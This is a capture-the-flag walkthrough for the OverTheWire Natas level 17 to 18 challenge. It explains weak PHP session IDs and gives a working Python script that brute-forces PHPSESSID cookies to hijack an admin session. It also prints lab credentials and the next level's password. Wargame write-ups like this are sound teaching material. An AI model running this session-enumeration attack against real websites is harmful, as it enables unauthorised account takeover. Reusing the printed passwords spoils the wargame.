---
title: "OverTheWire Natas — Level 17 → 18"
description: "A step by step tutorial for OverTheWire Natas Level 17 → 18."
pubDate: "2024-03-27"
slug: "overTheWire-Natas-Level-17-to-18"
category: "Web"
series: "natas"
seriesOrder: 18
difficulty: "Intermediate"
tags: ["overthewire", "web", "php", "cookies-sessions", "automation"]
officialUrl: "https://overthewire.org/wargames/natas/natas18.html"
comments: true
readingTime: 2
---

## Login

URL: <http://natas18.natas.labs.overthewire.org>  
Credentials: **natas18:6OG1PbKdVjyBlpxgD4DDbRG6ZLlCGgCJ**

```bash
# Using curl (optional):
curl -u natas18:6OG1PbKdVjyBlpxgD4DDbRG6ZLlCGgCJ 
  http://natas18.natas.labs.overthewire.org/
````

![homepage](/assets/images/natas/level-17-to-18/homepage.jpg)

---

## Task

The code shows that `admin` login is disabled, but sessions are handled with **PHPSESSID**.
IDs are assigned randomly between **1 and 640**.

That means: if we brute-force the session ID, we might stumble upon an **admin session**.

---

## A little bit of Theory

From the code:

```php
$maxid = 640;

function createID($user) {
  global $maxid;
  return rand(1, $maxid);
}

if ($_SESSION["admin"] == 1) {
  print "You are an admin...";
}
```

So all we need is:

1. Enumerate PHPSESSID values from `1` to `640`.
2. Check which one corresponds to an admin session.

---

## Solution

### Step 1: Python brute force

```python
import requests

URL = "http://natas18.natas.labs.overthewire.org/index.php"
s = requests.Session()
s.auth = ('natas18', '6OG1PbKdVjyBlpxgD4DDbRG6ZLlCGgCJ')

for sid in range(1, 641):
    r = s.get(URL, cookies={"PHPSESSID": str(sid)})
    if "Login as an admin" not in r.text:
        print(f"[+] Admin session found! PHPSESSID={sid}\n")
        print(r.text)
        break
```

* It tries all session IDs from 1 to 640.
* For each attempt, it injects `PHPSESSID` as a cookie.
* If the response does **not** contain "Login as an admin", it means we are in an **admin session**.

---

## Output

```
[+] Admin session found! PHPSESSID=119

You are an admin. The credentials for the next level are:
Username: natas19
Password: tnwER7PdfWkxsG4FNWUtoAZ9VyZTJqJr
```

![output](/assets/images/natas/level-17-to-18/output.jpg)

---

## Password

```
tnwER7PdfWkxsG4FNWUtoAZ9VyZTJqJr
```

---

## Troubleshooting

* **Always regular user?** → Make sure you loop from `1` to `640` inclusively.
* **Script stops too early?** → Check your condition; you want to break only if `"Login as an admin"` is **not** in the page.
* **Still not admin?** → Some sessions might expire quickly; just re-run the script.
* **Too slow?** → Optimize by running requests asynchronously or narrowing the range if you already spotted a pattern.

---

**Nice 🎉** That’s how you brute-forced PHP sessions to hijack an admin account.
On to **natas19** 🚀

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)

